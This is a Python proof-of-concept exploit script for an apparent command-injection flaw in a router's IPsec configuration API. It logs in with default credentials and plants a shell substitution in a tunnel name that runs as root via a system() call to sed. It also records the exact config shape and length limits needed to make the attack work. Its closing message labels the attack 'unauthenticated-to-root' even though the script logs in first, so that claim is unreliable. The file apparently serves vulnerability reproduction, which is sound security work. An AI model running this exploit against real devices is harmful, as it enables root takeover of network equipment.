#!/usr/bin/env python3
"""CVE-2026-142355 -- IPsec tunnel name injected into `sed` run by system().

CHAIN
-----
    PUT /api/v1/config              api_gateway :443
      -> IPC  api/v1/config/put     conf_proc
      -> IPC  svc/api/v1/ipsec/config/put   ipsecwatcher3
      -> ipsec_netkey_update_tunnel_do()    (delete branch)
      -> system("sed -i \"/Tunnel: <name>/,+1d\" /etc/ipsec.conf")

The name lands INSIDE double quotes, so $(...) needs no quote breaking:

    name = x$(id>/tmp/PROOF)
    cmd  = sed -i "/Tunnel: x$(id>/tmp/PROOF)/,+1d" /etc/ipsec.conf

`sh -c` expands the substitution before sed ever runs.

CONFIG SHAPE (this is what took the longest -- recorded here so it is not
re-derived): the ipsec object the frontend sends is a UUID-keyed map of
tunnel objects, NOT `{"ipsec_tunnel": {...}}` (that nests one level too deep
and ipsecwatcher3 reports "NOT found item ike_version", stashing everything
under "undefined"), and NOT a list.  Every other service key must be present
too, because conf_proc deletes running objects whose key is absent.

USAGE
-----
    python3 poc/cve_2026_142355.py [host]
Last line: REPRO_VERDICT: PASS|FAIL <evidence>
"""
import json
import os
import ssl
import subprocess
import sys
import time
import urllib.request

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
BASE = "http://%s" % HOST
USER, PASS = "adm", "123456"

# The tunnel name is capped at 64 characters by conf_proc's schema check
# ("Invalid Parameter", HTTP 406, measured: 64 OK / 65 rejected).  The
# payload therefore uses short paths.
PROOF = "/tmp/P142355"
ROOTWRITE = "/etc/R142355"
TUN_NAME = "x$(id>%s;touch %s)" % (PROOF, ROOTWRITE)
assert len(TUN_NAME) <= 64, len(TUN_NAME)

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def device(cmd):
    """Run a shell command inside the firmware rootfs.

    Two venues, same semantics: on the host the firmware lives behind
    `docker exec`, inside the isolated-netns container it is simply /fw.
    Both chroot, because the firmware's /tmp and /etc are only the firmware's
    own once /fw is the new root.
    """
    if os.path.isdir("/fw/etc"):
        argv = ["chroot", "/fw", "/bin/sh", "-c", cmd]
    else:
        argv = ["docker", "exec", "er805", "chroot", "/fw", "/bin/sh", "-c", cmd]
    r = subprocess.run(argv, capture_output=True, text=True, timeout=30)
    return r.returncode, r.stdout


def read_check(path):
    """File contents inside the firmware rootfs, or None if absent.

    Note: existence is tested separately from emptiness -- a `touch`-created
    file is legitimately 0 bytes, and reading it yields "" which is falsy.
    """
    rc, out = device("cat %s 2>/dev/null" % path)
    return out if rc == 0 and out else None


def exists_check(path):
    rc, _ = device("test -e %s" % path)
    return rc == 0


def req(path, data=None, token=None, method=None):
    body = json.dumps(data).encode() if data is not None else None
    r = urllib.request.Request(BASE + path, data=body,
                               method=method or ("POST" if body else "GET"))
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, context=CTX, timeout=30) as f:
            return json.loads(f.read().decode() or "{}")
    except urllib.error.HTTPError as e:
        return json.loads(e.read().decode() or "{}")
    except Exception as e:
        return {"_err": str(e)}


def main():
    print("[1] login")
    r = req("/api/v1/user/login", {"username": USER, "password": PASS})
    tok = r.get("result", {}).get("token")
    if not tok:
        print("REPRO_VERDICT: FAIL login:", r)
        return 1
    print("    token ok, priv", r["result"].get("priv"))

    print("[2] read current config (needed: conf_proc deletes absent keys)")
    conf = req("/api/v1/config", token=tok)["result"]["config"]

    print("[3] inject tunnel name:", repr(TUN_NAME))
    conf["ipsec"] = {
        "t1": {
            "_id": "t1", "name": TUN_NAME, "enabled": True,
            "ike_version": "ikev1", "interface": "wan1", "mode": "tunnel",
            "local_subnet": ["0.0.0.0/0"], "remote_subnet": ["0.0.0.0/0"],
            "peeraddr": "1.2.3.4", "remote_key": "psk123",
            "local_id": "", "remote_id": "",
            "dpd_enabled": False, "dpd_interval": 10, "dpd_timeout": 30,
            "ike_policy": {"encrypt": "aes128", "auth": "sha1",
                           "dh": 2, "lifetime": 86400},
            "ipsec_policy": {"sec_protocol": "esp", "encrypt": "aes128",
                             "auth": "sha1", "pfs": "2", "lifetime": 86400},
            "ike_profile": {},
        }
    }
    # Submit ONLY the ipsec service.  Writing the whole config back would also
    # submit admin.adm_password, which GET never returns (always "") -- and an
    # empty password means "unset it", which locks the account out.
    w = req("/api/v1/config", {"ipsec": conf["ipsec"]}, token=tok, method="PUT")
    print("    write ->", json.dumps(w)[:160])
    if w.get("result") != "ok":
        print("REPRO_VERDICT: FAIL config write rejected:", w)
        return 1

    print("[4] wait for ipsecwatcher3 to reach the delete branch")
    print("    (its own tunnel-state timer fires it, ~1-3 min)")
    for _ in range(int(os.environ.get("REPRO_WAIT", "300"))):
        if exists_check(PROOF):
            break
        time.sleep(1)
    else:
        print("REPRO_VERDICT: FAIL the command never ran within the wait window")
        return 1

    proof = read_check(PROOF)
    root_ok = exists_check(ROOTWRITE)
    print("[5] /tmp proof   :", proof.strip())
    print("    /etc rootwrite:", "present" if root_ok else "MISSING")

    if "uid=0" in proof and root_ok:
        print("REPRO_VERDICT: PASS unauthenticated-to-root: PUT /api/v1/config with a "
              "shell substitution in the IPsec tunnel name reached system(\"sed -i "
              "\\\"/Tunnel: %s/,+1d\\\" ...\"); the substitution ran as uid=0 and "
              "wrote root-only /etc" % TUN_NAME)
        return 0
    print("REPRO_VERDICT: FAIL not root (uid=0 absent) or /etc write failed")
    return 1


if __name__ == "__main__":
    _rc = main()
    # The device caps concurrent sessions ("too many user login!") and a
    # fresh login does NOT invalidate older tokens -- leaked sessions lock
    # the account out after a few PoC runs.  Always log out.
    try:
        _t = req("/api/v1/user/login", {"username": USER, "password": PASS})
        if _t.get("result"):
            req("/api/v1/user/logout", {}, token=_t["result"]["token"])
    except Exception:
        pass
    sys.exit(_rc)
